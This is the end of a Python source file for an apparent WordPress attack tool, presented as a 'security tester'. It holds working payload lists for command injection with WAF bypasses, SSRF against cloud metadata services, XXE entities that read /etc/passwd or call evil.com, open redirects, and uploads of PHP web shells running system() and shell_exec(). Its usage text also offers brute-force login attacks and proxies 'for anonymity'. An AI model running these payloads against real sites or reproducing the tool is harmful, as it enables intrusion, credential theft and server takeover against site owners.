        self.print_test_header("Advanced Security Tests", "Running advanced vulnerability checks")
        
        advanced_tests = [
            ("Command Injection", self.test_command_injection),
            ("SSRF", self.test_ssrf),
            ("XXE", self.test_xxe),
            ("Open Redirect", self.test_open_redirect),
            ("File Upload", self.test_file_upload),
            ("API Security", self.test_api_security)
        ]
        
        for test_name, test_func in advanced_tests:
            try:
                self.print_test_header(test_name, f"Running {test_name} test")
                test_func()
                time.sleep(0.3)
            except Exception as e:
                self.print_result("FAILED", f"Error in {test_name}: {str(e)[:50]}")

    def test_command_injection(self):
        """Test for command injection vulnerabilities"""
        self.print_result("INFO", "Testing for command injection vulnerabilities")
        
        test_url = self.base_url + "/"
        
        # Advanced command injection payloads
        payloads = [
            # Basic command injection
            '; ls -la',
            '| ls -la',
            '&& ls -la',
            '|| ls -la',
            '`ls -la`',
            '$(ls -la)',
            
            # System information
            '; id',
            '; whoami',
            '; pwd',
            '; uname -a',
            '; cat /etc/passwd',
            '; cat /etc/hosts',
            
            # Windows commands
            '; dir',
            '| dir',
            '&& dir',
            '; type C:\\windows\\win.ini',
            
            # Network commands
            '; ifconfig',
            '; ip addr',
            '; netstat -an',
            '; ping -c 1 127.0.0.1',
            
            # File operations
            '; touch /tmp/test.txt',
            '; echo "test" > /tmp/test.txt',
            '; rm /tmp/test.txt',
            
            # Blind command injection
            '; sleep 5',
            '| sleep 5',
            '&& sleep 5',
            '; ping -c 5 127.0.0.1',
            
            # WAF bypass techniques
            ';${IFS}ls${IFS}-la',
            ';ls${IFS}-la',
            ';ls$IFS-al',
            ';{ls,-la}',
            ';ls%20-la',
            ';ls%09-la',
            
            # Encoded payloads
            ';%6c%73%20%2d%6c%61',  # ls -la in URL encoding
            ';l\u0073 -la',  # Unicode bypass
        ]
        
        test_params = ['cmd', 'command', 'exec', 'ping', 'host', 'ip', 'file', 'path']
        
        vulnerabilities_found = 0
        
        for param in test_params:
            for payload in payloads[:20]:  # Limit to 20 payloads per parameter
                test_url_full = f"{test_url}?{param}={urllib.parse.quote(payload)}"
                
                # Time-based detection for blind injection
                if 'sleep' in payload or 'ping' in payload:
                    start_time = time.time()
                    response = self.safe_request(test_url_full, timeout=10, bypass_waf=True)
                    response_time = time.time() - start_time
                    
                    if response and response_time > 5:
                        self.print_result("CRITICAL",
                                        f"Time-based command injection in parameter '{param}'",
                                        test_url_full,
                                        f"Response time: {response_time:.2f}s | Payload: {payload}")
                        self.add_critical_issue(f"Command injection in parameter '{param}'", test_url_full)
                        vulnerabilities_found += 1
                        break
                else:
                    response = self.safe_request(test_url_full, timeout=5, bypass_waf=True)
                    
                    if response and response.status_code == 200:
                        # Check for command output in response
                        command_indicators = [
                            'root:x:0:0',
                            'bin/bash',
                            'total ',
                            'drwxr-xr-x',
                            'uid=',
                            'gid=',
                            'whoami',
                            'pwd',
                            'uname',
                            'inet ',
                            'bytes from',
                            'Directory of',
                            '<DIR>',
                            'Volume in drive'
                        ]
                        
                        for indicator in command_indicators:
                            if indicator in response.text:
                                self.print_result("CRITICAL",
                                                f"Command injection vulnerability in parameter '{param}'",
                                                test_url_full,
                                                f"Payload: {payload} | Output: {indicator}")
                                self.add_critical_issue(f"Command injection in parameter '{param}'", test_url_full)
                                vulnerabilities_found += 1
                                return True
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No command injection vulnerabilities detected")
            return False
        return True

    def test_ssrf(self):
        """Test for Server-Side Request Forgery vulnerabilities"""
        self.print_result("INFO", "Testing for SSRF vulnerabilities")
        
        # Test URLs and endpoints that might be vulnerable
        test_endpoints = [
            self.base_url + '/',
            self.base_url + '/wp-admin/admin-ajax.php',
            self.base_url + '/xmlrpc.php'
        ]
        
        # Internal services and URLs to test
        internal_targets = [
            # Localhost addresses
            'http://127.0.0.1',
            'http://localhost',
            'http://0.0.0.0',
            'http://[::1]',
            
            # Internal network ranges
            'http://192.168.1.1',
            'http://10.0.0.1',
            'http://172.16.0.1',
            
            # Cloud metadata services
            'http://169.254.169.254',  # AWS, GCP, Azure
            'http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/user-data',
            'http://metadata.google.internal',  # GCP
            'http://169.254.169.254/metadata/instance',  # Azure
            
            # File protocol
            'file:///etc/passwd',
            'file:///c:/windows/win.ini',
            
            # Other protocols
            'gopher://127.0.0.1:80/_GET%20/index.html',
            'dict://127.0.0.1:6379/info',
            
            # Internal services
            'http://127.0.0.1:22',  # SSH
            'http://127.0.0.1:3306',  # MySQL
            'http://127.0.0.1:5432',  # PostgreSQL
            'http://127.0.0.1:6379',  # Redis
            'http://127.0.0.1:11211',  # Memcached
        ]
        
        test_params = ['url', 'image', 'load', 'file', 'path', 'redirect', 'src', 'href', 'location']
        
        vulnerabilities_found = 0
        
        for endpoint in test_endpoints[:2]:  # Limit endpoints
            for param in test_params:
                for target in internal_targets[:10]:  # Limit targets
                    test_url = f"{endpoint}?{param}={urllib.parse.quote(target)}"
                    response = self.safe_request(test_url, timeout=5, bypass_waf=True)
                    
                    if response and response.status_code == 200:
                        # Check for internal data in response
                        internal_indicators = [
                            'root:x:0:0',
                            'aws',
                            'metadata',
                            'internal',
                            'localhost',
                            '127.0.0.1',
                            '192.168.',
                            '10.0.',
                            '172.16.',
                            'cloud',
                            'instance',
                            'ami-',
                            'ssh-rsa',
                            'mysql',
                            'redis',
                            'postgres'
                        ]
                        
                        for indicator in internal_indicators:
                            if indicator.lower() in response.text.lower():
                                self.print_result("CRITICAL",
                                                f"SSRF vulnerability in parameter '{param}'",
                                                test_url,
                                                f"Accessed internal resource: {target}")
                                self.add_critical_issue(f"SSRF vulnerability in parameter '{param}'", test_url)
                                vulnerabilities_found += 1
                                return True
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No SSRF vulnerabilities detected")
            return False
        return True

    def test_xxe(self):
        """Test for XML External Entity vulnerabilities"""
        self.print_result("INFO", "Testing for XXE vulnerabilities")
        
        # XXE payloads
        xxe_payloads = [
            # Basic XXE
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>''',
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://evil.com/xxe.dtd">%remote;]><root/>''',
            
            # Out-of-band XXE
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://evil.com/xxe.dtd">%dtd;]><root/>''',
            
            # Blind XXE
            '''<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"><!ENTITY % dtd SYSTEM "http://evil.com/xxe.dtd">%dtd;]><root/>''',
            
            # Error-based XXE
            '''<!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % error "<!ENTITY &#x25; eval SYSTEM 'file:///etc/passwd'>">%error;%eval;]><root/>''',
            
            # SVG XXE
            '''<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100"><image xlink:href="expect://id"></image></svg>''',
        ]
        
        # Test endpoints that might accept XML
        xml_endpoints = [
            self.base_url + '/xmlrpc.php',
            self.base_url + '/wp-json/wp/v2/posts',
            self.base_url + '/api/',
            self.base_url + '/soap/',
            self.base_url + '/rest/'
        ]
        
        vulnerabilities_found = 0
        
        for endpoint in xml_endpoints:
            # First check if endpoint exists
            response = self.safe_request(endpoint)
            if not response or response.status_code != 200:
                continue
            
            for payload in xxe_payloads[:3]:  # Limit payloads
                headers = {
                    'Content-Type': 'application/xml',
                    'Content-Type': 'text/xml'
                }
                
                response = self.safe_request(endpoint, method="POST", 
                                           data=payload, headers=headers, timeout=5, bypass_waf=True)
                
                if response and response.status_code == 200:
                    # Check for XXE indicators
                    xxe_indicators = [
                        'root:x:0:0',
                        '<?xml',
                        'XML',
                        'Entity',
                        'DOCTYPE',
                        'SYSTEM',
                        'file://',
                        'base64'
                    ]
                    
                    for indicator in xxe_indicators:
                        if indicator in response.text:
                            self.print_result("CRITICAL",
                                            f"XXE vulnerability at {endpoint}",
                                            endpoint,
                                            f"Payload triggered response with: {indicator}")
                            self.add_critical_issue(f"XXE vulnerability at {endpoint}", endpoint)
                            vulnerabilities_found += 1
                            return True
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No XXE vulnerabilities detected")
            return False
        return True

    def test_open_redirect(self):
        """Test for open redirect vulnerabilities"""
        self.print_result("INFO", "Testing for open redirect vulnerabilities")
        
        test_url = self.base_url + "/"
        
        # Open redirect payloads with different techniques
        redirect_payloads = [
            # External domains
            'http://evil.com',
            'https://evil.com',
            '//evil.com',
            '\\evil.com',
            
            # Protocol relative
            '//evil.com/path',
            '///evil.com',
            
            # JavaScript URLs
            'javascript:alert(1)',
            'javascript:alert(document.domain)',
            'javascript://evil.com',
            
            # Data URLs
            'data:text/html,<script>alert(1)</script>',
            
            # Encoded payloads
            '%2F%2Fevil.com',
            '%5C%5Cevil.com',
            'javascrip%74:alert(1)',
            
            # Bypass techniques
            '/\\evil.com',
            '/\/evil.com',
            'http:/\/evil.com',
            'http://' + self.base_url.split('//')[1] + '.evil.com',
            
            # Double encoding
            '%2565vil.com',
            '%252f%252fevil.com',
            
            # Unicode bypass
            '\u0065vil.com',
            'http://evil。com',
            'http://evil%2ecom',
        ]
        
        test_params = ['redirect', 'url', 'next', 'return', 'to', 'goto', 'destination', 'r', 'u']
        
        vulnerabilities_found = 0
        
        for param in test_params:
            for payload in redirect_payloads[:15]:  # Limit payloads
                test_url_full = f"{test_url}?{param}={urllib.parse.quote(payload)}"
                response = self.safe_request(test_url_full, allow_redirects=False, timeout=5)
                
                if response and response.status_code in [301, 302, 307, 308]:
                    location = response.headers.get('Location', '')
                    if location and ('evil.com' in location or 'javascript:' in location or 'data:' in location):
                        self.print_result("CRITICAL",
                                         f"Open redirect vulnerability in parameter '{param}'",
                                         test_url_full,
                                         f"Redirects to: {location[:100]}")
                        self.add_critical_issue(f"Open redirect in parameter '{param}'", test_url_full)
                        vulnerabilities_found += 1
                        return True
                    
                    # Also check for partial matches
                    if location and ('//' in location and self.base_url not in location):
                        self.print_result("WARNING",
                                         f"Possible open redirect in parameter '{param}'",
                                         test_url_full,
                                         f"Redirects to external location: {location[:100]}")
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No open redirect vulnerabilities detected")
            return False
        return True

    def test_file_upload(self):
        """Test for file upload vulnerabilities"""
        self.print_test_header("File Upload Test", "Testing for unrestricted file upload vulnerabilities")
        
        upload_urls = [
            self.base_url + '/wp-admin/async-upload.php',
            self.base_url + '/wp-admin/media-upload.php',
            self.base_url + '/wp-content/uploads/',
            self.base_url + '/admin/upload.php',
            self.base_url + '/upload.php'
        ]
        
        vulnerabilities_found = 0
        
        for upload_url in upload_urls:
            # Check if upload endpoint exists
            response = self.safe_request(upload_url)
            if not response or response.status_code != 200:
                continue
            
            if 'upload' in response.text.lower() or 'file' in response.text.lower():
                self.print_result("INFO", f"Upload endpoint found: {upload_url}", upload_url)
                
                # Test different file upload bypass techniques
                test_files = [
                    # PHP files with different extensions
                    ('test.php', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test.php5', '<?php system($_GET["cmd"]); ?>', 'application/x-php'),
                    ('test.phtml', '<?php echo "PHTML"; ?>', 'application/x-httpd-php'),
                    ('test.phar', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Double extensions
                    ('test.jpg.php', '<?php phpinfo(); ?>', 'image/jpeg'),
                    ('test.png.php5', '<?php system("id"); ?>', 'image/png'),
                    ('test.gif.phtml', '<?php echo shell_exec($_GET["cmd"]); ?>', 'image/gif'),
                    
                    # Null byte injection
                    ('test.jpg%00.php', '<?php phpinfo(); ?>', 'image/jpeg'),
                    ('test.png\x00.php', '<?php phpinfo(); ?>', 'image/png'),
                    
                    # Case manipulation
                    ('test.PhP', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test.PHP', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test.Php', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Extra dots
                    ('test..php', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test...php', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test....php', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Spaces
                    ('test .php', '<?php phpinfo(); ?>', 'application/x-php'),
                    ('test. php', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Semicolon
                    ('test.php;.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
                    ('test.php%3b.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
                    
                    # URL encoding
                    ('test.%70%68%70', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Unicode
                    ('test.p\u0068p', '<?php phpinfo(); ?>', 'application/x-php'),
                    
                    # Reverse string
                    ('test.pph', '<?php phpinfo(); ?>', 'application/x-php'),
                ]
                
                for filename, content, mime_type in test_files[:10]:  # Limit tests
                    # Create multipart form data
                    boundary = '----WebKitFormBoundary' + ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=16))
                    
                    # Build multipart body
                    body = f'--{boundary}\r\n'
                    body += f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
                    body += f'Content-Type: {mime_type}\r\n\r\n'
                    body += content + '\r\n'
                    body += f'--{boundary}--\r\n'
                    
                    headers = {
                        'Content-Type': f'multipart/form-data; boundary={boundary}',
                        'Content-Length': str(len(body.encode('utf-8')))
                    }
                    
                    try:
                        upload_response = self.safe_request(upload_url, method="POST", 
                                                          data=body.encode('utf-8'), 
                                                          headers=headers, timeout=10)
                        
                        if upload_response and upload_response.status_code == 200:
                            # Check for successful upload indicators
                            upload_indicators = [
                                'uploaded',
                                'success',
                                'file',
                                'http',
                                '.php',
                                'phpinfo',
                                'PHP Version'
                            ]
                            
                            for indicator in upload_indicators:
                                if indicator.lower() in upload_response.text.lower():
                                    self.print_result("CRITICAL",
                                                     f"File upload vulnerability at {upload_url}",
                                                     upload_url,
                                                     f"File: {filename} | MIME: {mime_type}")
                                    self.add_critical_issue(f"File upload vulnerability at {upload_url}", upload_url)
                                    vulnerabilities_found += 1
                                    return True
                    
                    except Exception as e:
                        continue
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No file upload vulnerabilities detected")
            return False
        return True

    def test_api_security(self):
        """Test for API security vulnerabilities"""
        self.print_test_header("API Security Test", "Testing API endpoints for security issues")
        
        # Discover API endpoints
        api_endpoints = []
        
        # Common WordPress API endpoints
        wp_api_endpoints = [
            '/wp-json/',
            '/wp-json/wp/v2/',
            '/wp-json/wp/v2/users',
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/pages',
            '/wp-json/wp/v2/comments',
            '/wp-json/wp/v2/media',
            '/wp-json/wp/v2/types',
            '/wp-json/wp/v2/taxonomies',
            '/wp-json/wp/v2/categories',
            '/wp-json/wp/v2/tags',
        ]
        
        # General API endpoints
        general_api_endpoints = [
            '/api/',
            '/api/v1/',
            '/api/v2/',
            '/rest/',
            '/rest/api/',
            '/graphql',
            '/soap/',
            '/xmlrpc.php',
            '/json-api/',
            '/oauth/',
        ]
        
        # Check WordPress API endpoints
        for endpoint in wp_api_endpoints:
            url = self.base_url + endpoint
            response = self.safe_request(url)
            if response and response.status_code == 200:
                api_endpoints.append((url, 'WordPress REST API'))
                self.print_result("INFO", f"WordPress API endpoint found: {url}")
        
        # Check general API endpoints
        for endpoint in general_api_endpoints:
            url = self.base_url + endpoint
            response = self.safe_request(url)
            if response and response.status_code == 200:
                api_endpoints.append((url, 'General API'))
                self.print_result("INFO", f"API endpoint found: {url}")
        
        if not api_endpoints:
            self.print_result("INFO", "No API endpoints found")
            return False
        
        vulnerabilities_found = 0
        
        # Test each API endpoint
        for api_url, api_type in api_endpoints:
            self.print_result("INFO", f"Testing {api_type}: {api_url}")
            
            # Test HTTP methods
            methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'OPTIONS']
            
            for method in methods:
                test_response = self.safe_request(api_url, method=method, timeout=5)
                
                if test_response:
                    # Check for security headers
                    security_headers = ['X-Content-Type-Options', 'X-Frame-Options', 
                                       'Content-Security-Policy', 'Strict-Transport-Security']
                    
                    missing_headers = []
                    for header in security_headers:
                        if header not in test_response.headers:
                            missing_headers.append(header)
                    
                    if missing_headers:
                        self.print_result("WARNING",
                                         f"Missing security headers in {method} {api_url}",
                                         api_url,
                                         f"Missing: {', '.join(missing_headers)}")
                    
                    # Check for sensitive data exposure
                    sensitive_patterns = [
                        r'password[=:]["\']([^"\']+)["\']',
                        r'token[=:]["\']([^"\']+)["\']',
                        r'secret[=:]["\']([^"\']+)["\']',
                        r'key[=:]["\']([^"\']+)["\']',
                        r'api[_-]?key[=:]["\']([^"\']+)["\']',
                    ]
                    
                    for pattern in sensitive_patterns:
                        matches = re.findall(pattern, test_response.text, re.IGNORECASE)
                        if matches:
                            self.print_result("CRITICAL",
                                             f"Sensitive data exposure in {method} {api_url}",
                                             api_url,
                                             f"Pattern matched: {pattern}")
                            self.add_critical_issue(f"Sensitive data exposure in API", api_url)
                            vulnerabilities_found += 1
            
            # Test for IDOR (Insecure Direct Object Reference)
            if '/users/' in api_url or '/posts/' in api_url or '/comments/' in api_url:
                # Try to access other users' resources
                test_ids = [1, 2, 100, 999]
                
                for test_id in test_ids:
                    test_id_url = api_url.rstrip('/') + f'/{test_id}'
                    id_response = self.safe_request(test_id_url, timeout=5)
                    
                    if id_response and id_response.status_code == 200:
                        self.print_result("WARNING",
                                         f"Possible IDOR vulnerability at {test_id_url}",
                                         test_id_url,
                                         f"Resource ID {test_id} accessible without authentication")
            
            # Test for excessive data exposure
            if test_response and len(test_response.text) > 10000:  # Large response
                self.print_result("WARNING",
                                 f"Large response from {api_url}",
                                 api_url,
                                 f"Response size: {len(test_response.text):,} bytes - may expose too much data")
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No critical API vulnerabilities detected")
            return False
        return True

    def show_all_commands(self):
        """Display all available commands with examples"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📖 ALL COMMANDS & EXAMPLES")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        commands = [
            {
                "command": "python3 wp_security_tester.py --url https://example.com",
                "description": "Interactive mode with target URL",
                "example": "python3 wp_security_tester.py --url https://example.com"
            },
            {
                "command": "python3 wp_security_tester.py --url https://example.com --full",
                "description": "Run comprehensive security scan",
                "example": "python3 wp_security_tester.py --url https://wordpress-site.com --full"
            },
            {
                "command": "--brute [--username USER] [--password PASS] [--userlist FILE] [--passlist FILE]",
                "description": "Brute force attack with different modes",
                "examples": [
                    "python3 wp_security_tester.py --url https://example.com --brute (Full attack)",
                    "python3 wp_security_tester.py --url https://example.com --brute --username admin (Password list + specific user)",
                    "python3 wp_security_tester.py --url https://example.com --brute --password admin123 (Username list + specific password)",
                    "python3 wp_security_tester.py --url https://example.com --brute --username admin --password admin123 (Single credential)"
                ]
            },
            {
                "command": "--vuln TYPE",
                "description": "Test specific vulnerability type",
                "examples": [
                    "python3 wp_security_tester.py --url https://example.com --vuln sql (SQL Injection)",
                    "python3 wp_security_tester.py --url https://example.com --vuln xss (Cross-Site Scripting)",
                    "python3 wp_security_tester.py --url https://example.com --vuln lfi (Local File Inclusion)",
                    "python3 wp_security_tester.py --url https://example.com --vuln rfi (Remote File Inclusion)",
                    "python3 wp_security_tester.py --url https://example.com --vuln xxe (XML External Entity)",
                    "python3 wp_security_tester.py --url https://example.com --vuln ssrf (Server-Side Request Forgery)",
                    "python3 wp_security_tester.py --url https://example.com --vuln command (Command Injection)",
                    "python3 wp_security_tester.py --url https://example.com --vuln redirect (Open Redirect)",
                    "python3 wp_security_tester.py --url https://example.com --vuln upload (File Upload)",
                    "python3 wp_security_tester.py --url https://example.com --vuln dir (Directory Listing)"
                ]
            },
            {
                "command": "--proxy URL",
                "description": "Use proxy for requests",
                "example": "python3 wp_security_tester.py --url https://example.com --proxy http://127.0.0.1:8080"
            },
            {
                "command": "--proxylist FILE",
                "description": "Use proxy list from file",
                "example": "python3 wp_security_tester.py --url https://example.com --proxylist proxies.txt"
            },
            {
                "command": "--userlist FILE --passlist FILE",
                "description": "Use custom wordlists",
                "example": "python3 wp_security_tester.py --url https://example.com --userlist users.txt --passlist passwords.txt"
            },
            {
                "command": "--delay SECONDS --workers NUM",
                "description": "Configure request delay and workers",
                "example": "python3 wp_security_tester.py --url https://example.com --delay 1 --workers 10"
            },
            {
                "command": "Interactive Menu Options",
                "description": "Available in interactive mode",
                "options": [
                    "1. Run Comprehensive Security Scan",
                    "2. Brute Force Login Attack",
                    "3. Test Specific Vulnerability",
                    "4. Load Custom Wordlists",
                    "5. Configure Proxy Settings",
                    "6. View Current Results",
                    "7. Generate Report",
                    "8. Test Single Credential",
                    "9. Scan Settings",
                    "10. Advanced Vulnerability Tests",
                    "11. Show All Commands (this menu)",
                    "0. Exit"
                ]
            }
        ]
        
        for i, cmd in enumerate(commands, 1):
            print(f"\n{Fore.YELLOW}{i}. {cmd['command']}{Style.RESET_ALL}")
            print(f"   {Fore.CYAN}Description:{Style.RESET_ALL} {cmd['description']}")
            
            if 'example' in cmd:
                print(f"   {Fore.GREEN}Example:{Style.RESET_ALL} {cmd['example']}")
            
            if 'examples' in cmd:
                print(f"   {Fore.GREEN}Examples:{Style.RESET_ALL}")
                for ex in cmd['examples']:
                    print(f"     • {ex}")
            
            if 'options' in cmd:
                print(f"   {Fore.GREEN}Options:{Style.RESET_ALL}")
                for opt in cmd['options']:
                    print(f"     • {opt}")
        
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📝 USAGE NOTES:")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        notes = [
            "1. Always test on authorized systems only",
            "2. Use --delay to avoid rate limiting",
            "3. Use --proxy for anonymity",
            "4. Custom wordlists improve success rate",
            "5. Reports are saved in wp_security_results/ directory",
            "6. All modes work independently (full, brute, vuln)",
            "7. Interactive mode provides full control",
            "8. Advanced tests include bypass techniques"
        ]
        
        for note in notes:
            print(f"{Fore.WHITE}• {note}{Style.RESET_ALL}")
        
        print(f"\n{Fore.GREEN}[*] Example workflow:{Style.RESET_ALL}")
        print(f"  1. python3 wp_security_tester.py --url https://target.com --full")
        print(f"  2. Review report for vulnerabilities")
        print(f"  3. python3 wp_security_tester.py --url https://target.com --brute --userlist custom_users.txt")
        print(f"  4. Test specific vulns: --vuln sql --vuln xss")
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...{Style.RESET_ALL}")

def print_usage():
    """Print usage instructions"""
    print(f"""
{Fore.CYAN}WordPress Security Tester v4.0 - Usage{Style.RESET_ALL}

{Fore.YELLOW}Basic Usage:{Style.RESET_ALL}
  python3 wp_security_tester.py --url https://example.com

{Fore.YELLOW}Advanced Options:{Style.RESET_ALL}
  --url URL              Target WordPress site URL (required)
  --proxy PROXY          Use proxy (e.g., http://127.0.0.1:8080)
  --userlist FILE        Custom username wordlist
  --passlist FILE        Custom password wordlist
  --proxylist FILE       Proxy list file
  --delay SECONDS        Delay between requests (default: 0.5)
  --workers NUM          Number of concurrent workers (default: 5)
  --full                 Run full comprehensive scan
  --brute                Run brute force attack only
  --vuln TYPE            Test specific vulnerability
  --username USER        Specific username for brute force
  --password PASS        Specific password for brute force
  --help                 Show this help message

{Fore.YELLOW}Brute Force Modes:{Style.RESET_ALL}
  Mode 1: Full attack (Username list + Password list)
    python3 wp_security_tester.py --url https://example.com --brute
  
  Mode 2: Username list + Specific password
    python3 wp_security_tester.py --url https://example.com --brute --password admin123
  
  Mode 3: Specific username + Password list
    python3 wp_security_tester.py --url https://example.com --brute --username admin
  
  Mode 4: Single credential test
    python3 wp_security_tester.py --url https://example.com --brute --username admin --password admin123

{Fore.YELLOW}Vulnerability Types:{Style.RESET_ALL}
  sql       - SQL Injection
  xss       - Cross-Site Scripting
  lfi       - Local File Inclusion
  rfi       - Remote File Inclusion
  xxe       - XML External Entity
  ssrf      - Server-Side Request Forgery
  command   - Command Injection
  redirect  - Open Redirect
  upload    - File Upload
  dir       - Directory Listing

{Fore.YELLOW}Examples:{Style.RESET_ALL}
  # Comprehensive scan
  python3 wp_security_tester.py --url https://example.com --full
  
  # Brute force with custom lists
  python3 wp_security_tester.py --url https://example.com --brute --userlist users.txt --passlist passwords.txt
  
  # Test specific vulnerabilities
  python3 wp_security_tester.py --url https://example.com --vuln sql --vuln xss
  
  # Use proxy and custom delay
  python3 wp_security_tester.py --url https://example.com --proxy http://127.0.0.1:8080 --delay 1
  
  # Single credential test
  python3 wp_security_tester.py --url https://example.com --brute --username admin --password admin123
  
  # All modes combined
  python3 wp_security_tester.py --url https://example.com --full --brute --vuln sql --vuln xss

{Fore.YELLOW}Interactive Mode:{Style.RESET_ALL}
  python3 wp_security_tester.py
    """)

def main():
    """Main entry point"""
    import argparse
    
    parser = argparse.ArgumentParser(description='WordPress Security Tester v4.0', add_help=False)
    parser.add_argument('--url', help='Target WordPress URL')
    parser.add_argument('--proxy', help='Proxy URL')
    parser.add_argument('--userlist', help='Username wordlist file')
    parser.add_argument('--passlist', help='Password wordlist file')
    parser.add_argument('--proxylist', help='Proxy list file')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between requests')
    parser.add_argument('--workers', type=int, default=5, help='Number of workers')
    parser.add_argument('--username', help='Specific username for brute force')
    parser.add_argument('--password', help='Specific password for brute force')
    parser.add_argument('--full', action='store_true', help='Run full scan')
    parser.add_argument('--brute', action='store_true', help='Run brute force only')
    parser.add_argument('--vuln', help='Test specific vulnerability (can be used multiple times)', action='append')
    parser.add_argument('--help', action='store_true', help='Show help')
    
    try:
        args = parser.parse_args()
    except:
        print_usage()
        return
    
    if args.help or len(sys.argv) == 1:
        print_usage()
        
        if len(sys.argv) == 1:
            # Interactive mode
            print(f"\n{Fore.CYAN}Starting interactive mode...{Style.RESET_ALL}")
            url = input(f"{Fore.YELLOW}Enter WordPress site URL: {Style.RESET_ALL}").strip()
            if not url:
                print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
                return
            
            if not url.startswith(('http://', 'https://')):
                url = 'http://' + url
            
            proxy = input(f"{Fore.YELLOW}Proxy URL (optional, e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
            proxies = {'http': proxy, 'https': proxy} if proxy else None
            
            tester = WordPressSecurityTester(base_url=url, proxies=proxies)
            tester.interactive_menu()
        return
    
    if not args.url:
        print(f"{Fore.RED}[!] URL is required. Use --url option.{Style.RESET_ALL}")
        print_usage()
        return
    
    # Configure tester
    proxies = None
    if args.proxy:
        proxies = {'http': args.proxy, 'https': args.proxy}
    
    tester = WordPressSecurityTester(
        base_url=args.url,
        proxies=proxies,
        delay=args.delay
    )
    
    # Load custom wordlists if provided
    if args.userlist:
        tester.load_wordlists(username_file=args.userlist)
    if args.passlist:
        tester.load_wordlists(password_file=args.passlist)
    if args.proxylist:
        tester.load_proxy_list(args.proxylist)
    
    # Run requested tests
    if args.full:
        tester.run_comprehensive_scan()
    
    if args.brute:
        # Determine brute force mode based on provided parameters
        if args.username and args.password:
            # Single credential test
            tester.brute_force_attack(mode="single", 
                                     specific_username=args.username,
                                     specific_password=args.password,
                                     max_workers=args.workers)
        elif args.username:
            # Specific username + password list
            tester.brute_force_attack(mode="password_only",
                                     specific_username=args.username,
                                     max_workers=args.workers)
        elif args.password:
            # Username list + specific password
            tester.brute_force_attack(mode="username_only",
                                     specific_password=args.password,
                                     max_workers=args.workers)
        else:
            # Full attack (username list + password list)
            tester.brute_force_attack(mode="both",
                                     max_workers=args.workers)
    
    if args.vuln:
        vulnerability_tests = {
            'sql': tester.test_sql_injection,
            'xss': tester.test_xss_vulnerabilities,
            'lfi': tester.test_file_inclusion,
            'rfi': tester.test_file_inclusion,
            'xxe': tester.test_xxe,
            'ssrf': tester.test_ssrf,
            'command': tester.test_command_injection,
            'redirect': tester.test_open_redirect,
            'upload': tester.test_file_upload,
            'dir': tester.test_directory_listing
        }
        
        for vuln_type in args.vuln:
            if vuln_type in vulnerability_tests:
                vulnerability_tests[vuln_type]()
            else:
                print(f"{Fore.RED}[!] Unknown vulnerability type: {vuln_type}{Style.RESET_ALL}")
                print(f"{Fore.YELLOW}Available types: {', '.join(vulnerability_tests.keys())}{Style.RESET_ALL}")
    
    # If no specific tests requested, run interactive mode
    if not (args.full or args.brute or args.vuln):
        tester.interactive_menu()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()
        sys.exit(1)